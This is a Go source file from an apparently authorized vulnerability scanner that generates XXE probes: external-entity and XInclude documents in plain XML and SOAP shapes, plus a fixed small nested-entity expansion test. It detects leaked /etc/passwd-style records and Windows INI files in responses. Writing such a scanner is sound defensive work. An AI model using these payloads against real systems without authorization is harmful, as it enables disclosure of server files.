package xxeprobe

import (
	"fmt"
	"sort"
	"strings"
)

// ---------------------------------------------------------------- document shapes
//
// An XML sink is reached through a TRANSPORT, and the transport is part of the
// test: the same parser that happily reads a bare `<probe>` document often sits
// behind a SOAP dispatcher that rejects anything that is not an Envelope, and an
// adapter that only speaks one of the two reports "no XML here" at half the XML
// endpoints it meets. So every probe below is rendered through a shape, and the
// shape is chosen by what the endpoint ACCEPTS (see Tool.acceptsXML) rather than
// by the path's spelling.

// shape renders a probe document for one transport.
type shape struct {
	name   string // human label used in findings and output
	ctype  string // Content-Type to send
	root   string // DOCTYPE root element name; must match the document root
	action bool   // send a SOAPAction header (SOAP 1.1 dispatchers often require one)
}

var (
	plainXML = shape{name: "xml", ctype: "application/xml", root: "probe"}
	soapXML  = shape{name: "soap", ctype: "text/xml; charset=utf-8", root: "soap:Envelope", action: true}
)

// shapes is the transport order: a bare document first, because it is the
// weaker assumption, then a SOAP envelope.
var shapes = []shape{plainXML, soapXML}

// doc renders a full document. dtd is the content of the internal DTD subset
// (empty for no DOCTYPE at all), inner the raw XML placed inside the probe
// element. Both are built by this package; nothing from the target is echoed
// back into a document.
func (s shape) doc(dtd, inner string) string {
	var b strings.Builder
	b.WriteString(`<?xml version="1.0" encoding="UTF-8"?>`)
	if dtd != "" {
		fmt.Fprintf(&b, "<!DOCTYPE %s [%s]>", s.root, dtd)
	}
	if s.name == soapXML.name {
		b.WriteString(`<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>`)
		b.WriteString(`<probe>` + inner + `</probe>`)
		b.WriteString(`</soap:Body></soap:Envelope>`)
		return b.String()
	}
	b.WriteString(`<probe>` + inner + `</probe>`)
	return b.String()
}

// malformed is a document that is NOT well-formed (the tags cross). It is the
// control that tells an XML parser apart from an endpoint that returns 200 to
// any body at all: a parser must react differently to the two.
func (s shape) malformed() string {
	if s.name == soapXML.name {
		return `<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">` +
			`<soap:Body><probe><data>x</soap:Body></probe></soap:Envelope>`
	}
	return `<?xml version="1.0"?><probe><data>x</probe></data>`
}

// entityName is the general entity every external-entity probe declares. It is
// ours, not the target's: no probe reuses a name it saw in a response.
const entityName = "tytoxxe"

// externalEntityDTD declares one external general entity pointing at uri.
func externalEntityDTD(uri string) string {
	return fmt.Sprintf(`<!ENTITY %s SYSTEM "%s">`, entityName, uri)
}

// entityRefBody references the declared entity from element text, which is
// where a resolved entity's replacement text shows up.
func entityRefBody() string { return `<data>&` + entityName + `;</data>` }

// echoToken is the resolution-attempt probe's OWN echo control. It rides as
// plain element text in the SAME document as the entity declaration, so it
// travels the same code path on the target and needs no extra request.
//
// WHY A SECOND MARKER — this is a false positive this adapter shipped once. The
// resolution-attempt class is earned by seeing the URI we chose come back, and
// the DTD-less control document establishes that the endpoint does not simply
// reflect what it is sent. But a hardened parser REFUSES the DTD, and the
// refusal goes down the framework's error path, where a debug-mode 500 page
// echoes the request body — a path the DTD-less control (a 200) never reaches.
// The URI then comes back having been resolved by nothing at all. echoToken is
// carried where no entity resolution could ever surface it, so seeing it in the
// response means the response contains the REQUEST, not the parser's reaction
// to it, and the class is disqualified.
const echoToken = "tyto-xxe-echo-5nd2"

// resolveProbeBody is the resolution-attempt document's body: the entity
// reference, plus the echo control marker as ordinary element text.
func resolveProbeBody() string {
	return entityRefBody() + `<ctl>` + echoToken + `</ctl>`
}

// xincludeBody is the XInclude form of the same request. It exists because
// disabling DOCTYPE processing is the usual first hardening step, and a parser
// with XInclude still enabled reads the same files without any DTD at all — so
// an adapter that only sends a DOCTYPE calls such a parser safe.
func xincludeBody(uri string) string {
	return fmt.Sprintf(`<data xmlns:xi="http://www.w3.org/2001/XInclude">`+
		`<xi:include href="%s" parse="text"/></data>`, uri)
}

// ------------------------------------------------------- bounded expansion probe
//
// ENTITY EXPANSION IS A DENIAL-OF-SERVICE CLASS and tyto's guard treats dos as
// almost always forbidden. The exposure is still worth reporting, so this probe
// shows that the parser expands NESTED entities AT ALL and stops there:
// expansionUnit repeated expansionFanout^expansionDepth times is
// 2 * 8^3 = 1024 bytes of replacement text. That is orders of magnitude below
// anything that costs a target memory, and the probe is FIXED — there is no
// parameter that lets an operator turn it up, deliberately, because the next
// step from "prove it expands" is "exhaust the target" and this adapter does not
// take it. A target that prohibits DTD entity expansion (the correct setting)
// returns the document unexpanded or refuses it, and earns no finding.
const (
	expansionUnit    = "Aa"
	expansionFanout  = 8
	expansionDepth   = 3
	expansionMinRuns = 64 // decision threshold: see expansionRuns
)

// expansionDTD builds the bounded nested-entity declaration.
func expansionDTD() string {
	var b strings.Builder
	fmt.Fprintf(&b, `<!ENTITY %s0 "%s">`, entityName, expansionUnit)
	for lvl := 1; lvl <= expansionDepth; lvl++ {
		fmt.Fprintf(&b, `<!ENTITY %s%d "`, entityName, lvl)
		for i := 0; i < expansionFanout; i++ {
			fmt.Fprintf(&b, `&%s%d;`, entityName, lvl-1)
		}
		b.WriteString(`">`)
	}
	return b.String()
}

// expansionBody references the outermost nested entity.
func expansionBody() string {
	return fmt.Sprintf(`<data>&%s%d;</data>`, entityName, expansionDepth)
}

// expansionRuns returns the longest run of consecutive expansionUnit copies in s.
//
// WHY A RUN AND NOT A COUNT. The request itself contains the unit literally:
// the innermost declaration spells it once and the next level references it
// expansionFanout times, so an endpoint that merely echoes the request body
// back (a validator, a pretty-printer — one of the planted decoys does exactly
// this) shows a run of at most expansionFanout. A parser that actually expanded
// the nesting shows expansionFanout^expansionDepth. expansionMinRuns sits
// between the two with an order of magnitude of headroom either side, so the
// echo cannot reach it and a real expansion cannot miss it.
func expansionRuns(s string) int {
	best, cur := 0, 0
	for i := 0; i+len(expansionUnit) <= len(s); {
		if s[i:i+len(expansionUnit)] == expansionUnit {
			cur++
			if cur > best {
				best = cur
			}
			i += len(expansionUnit)
			continue
		}
		cur = 0
		i++
	}
	return best
}

// ------------------------------------------------------------- response reasoning
//
// Everything below decides from the RESPONSE TEXT whether a file came back. No
// function here knows a path, a hostname or a marker belonging to any lab: the
// tests are properties of the two file formats every XXE write-up reads, which
// is what a stranger's server would hand over.

// passwdLines returns the lines of s that have the shape of a Unix password
// database record: seven colon-separated fields whose third and fourth are
// numeric ids and whose last two are absolute paths. A response carrying one of
// those is a file the caller was not meant to read, whatever the file was called.
func passwdLines(s string) []string {
	// A retrieved file does not arrive on a line of its own. It arrives glued
	// into whatever envelope the endpoint answers with: the first record wears
	// the opening element, the last wears the closing one, and a JSON API hands
	// the whole file back as one string with the newlines escaped. Normalising
	// for that is not leniency — without it the FIRST record of every file, which
	// is the one an operator most wants quoted, is the one line the scanner
	// cannot see.
	s = strings.ReplaceAll(s, `\n`, "\n")
	var out []string
	for _, ln := range strings.Split(s, "\n") {
		if ln = cleanLine(ln); isPasswdLine(ln) {
			out = append(out, ln)
		}
	}
	return out
}

// cleanLine removes element markup and JSON string punctuation from one line.
func cleanLine(ln string) string {
	return strings.Trim(stripTags(ln), " \t\r\",")
}

// stripTags drops everything between angle brackets, so `<data>root:x:0:0:...`
// and `...:/bin/sh</data></result>` both reduce to the record they carry.
func stripTags(s string) string {
	var b strings.Builder
	depth := 0
	for _, r := range s {
		switch {
		case r == '<':
			depth++
		case r == '>' && depth > 0:
			depth--
		case depth == 0:
			b.WriteRune(r)
		}
	}
	return b.String()
}

func isPasswdLine(ln string) bool {
	f := strings.Split(ln, ":")
	if len(f) != 7 {
		return false
	}
	if f[0] == "" || strings.ContainsAny(f[0], " \t<>\"'") {
		return false
	}
	// fields 3 and 4 are the numeric uid and gid; both must be digits only.
	for _, n := range []string{f[2], f[3]} {
		if n == "" || len(n) > 10 {
			return false
		}
		for _, c := range n {
			if c < '0' || c > '9' {
				return false
			}
		}
	}
	// the home and shell fields of a real record are absolute paths.
	return strings.HasPrefix(f[5], "/") && strings.HasPrefix(f[6], "/")
}

// iniSections are section headers that together identify a Windows profile INI
// (the win.ini / system.ini family). One alone is weak — any INI file has
// sections — so iniFile requires two.
var iniSections = []string{"[fonts]", "[extensions]", "[mci extensions]", "[files]", "[mail]", "[drivers]"}

// iniFile reports whether s looks like a Windows profile INI, and returns the
// section headers it matched so the finding can quote what it saw.
func iniFile(s string) ([]string, bool) {
	low := strings.ToLower(s)
	var hit []string
	for _, sec := range iniSections {
		if strings.Contains(low, sec) {
			hit = append(hit, sec)
		}
	}
	return hit, len(hit) >= 2
}

// fileEvidence describes a file the parser handed back.
type fileEvidence struct {
	kind  string   // "unix account database" | "windows profile ini"
	lines []string // the quoted lines, capped
}

// readFileEvidence decides whether got contains file content that base (the
// benign control response from the same endpoint) did not. The control is what
// makes this a measurement rather than a pattern match: a page that always
// contains a passwd-shaped line proves nothing when it still contains it with
// no entity declared.
func readFileEvidence(got, base string) (fileEvidence, bool) {
	if lines := newLines(passwdLines(got), passwdLines(base)); len(lines) > 0 {
		return fileEvidence{kind: "unix account database", lines: cap3(lines)}, true
	}
	gotSec, gotOK := iniFile(got)
	if _, baseOK := iniFile(base); gotOK && !baseOK {
		return fileEvidence{kind: "windows profile ini", lines: cap3(gotSec)}, true
	}
	return fileEvidence{}, false
}

func newLines(got, base []string) []string {
	had := make(map[string]bool, len(base))
	for _, b := range base {
		had[b] = true
	}
	var out []string
	for _, g := range got {
		if !had[g] {
			out = append(out, g)
		}
	}
	return out
}

func cap3(in []string) []string {
	if len(in) > 3 {
		return in[:3]
	}
	return in
}

// ------------------------------------------------------------- fetch-proof chunk
//
// The external-fetch probe aims an entity at a URL ON THE TARGET ITSELF, which
// is in scope by construction and sends not one packet anywhere else. Proving
// the parser went and got it means recognising the content of that URL inside
// the XML response — so the adapter fetches the URL itself first and keeps a
// distinctive slice of what it served.

const chunkMin = 24 // a shorter slice is too likely to occur by accident

// distinctiveChunk picks the longest single line of body that appears in NONE of
// the exclude baselines, or "" when body has no such line long enough to be one.
//
// WHY THE EXCLUSIONS EXIST — this is a false positive this adapter shipped once.
// The longest line of a server-rendered homepage is very often the site-wide
// template: a nav bar, a footer, a stylesheet link. That line is on EVERY page
// the app renders, including the page it renders when the XML parser refuses the
// document. An adapter that takes it as the needle then "proves" a server-side
// fetch against a correctly configured parser, at high severity, because the
// error page wore the same nav bar as `/`. A needle that cannot distinguish "the
// parser fetched this URL" from "the app rendered a page" is not a needle, and
// declining the class is the honest answer — hence the "" return rather than a
// best guess.
func distinctiveChunk(body string, exclude ...string) string {
	lines := strings.Split(body, "\n")
	// Longest first, so the strongest usable needle wins and chrome is merely
	// skipped over rather than taking the slot.
	cand := make([]string, 0, len(lines))
	for _, ln := range lines {
		if ln = strings.TrimSpace(ln); len(ln) >= chunkMin {
			cand = append(cand, ln)
		}
	}
	sort.SliceStable(cand, func(i, j int) bool { return len(cand[i]) > len(cand[j]) })
	for _, ln := range cand {
		if len(ln) > 120 {
			ln = ln[:120]
		}
		if containsAny(exclude, ln) {
			continue
		}
		return ln
	}
	return ""
}

// containsAny reports whether needle occurs in any of the baselines.
func containsAny(baselines []string, needle string) bool {
	for _, b := range baselines {
		if b != "" && strings.Contains(b, needle) {
			return true
		}
	}
	return false
}

// excerpt returns up to n characters of s around the first occurrence of needle,
// so a finding quotes the material it decided on rather than asserting it.
func excerpt(s, needle string, n int) string {
	i := strings.Index(s, needle)
	if i < 0 {
		if len(s) > n {
			return strings.TrimSpace(s[:n])
		}
		return strings.TrimSpace(s)
	}
	start := i - n/4
	if start < 0 {
		start = 0
	}
	end := start + n
	if end > len(s) {
		end = len(s)
	}
	return strings.TrimSpace(s[start:end])
}
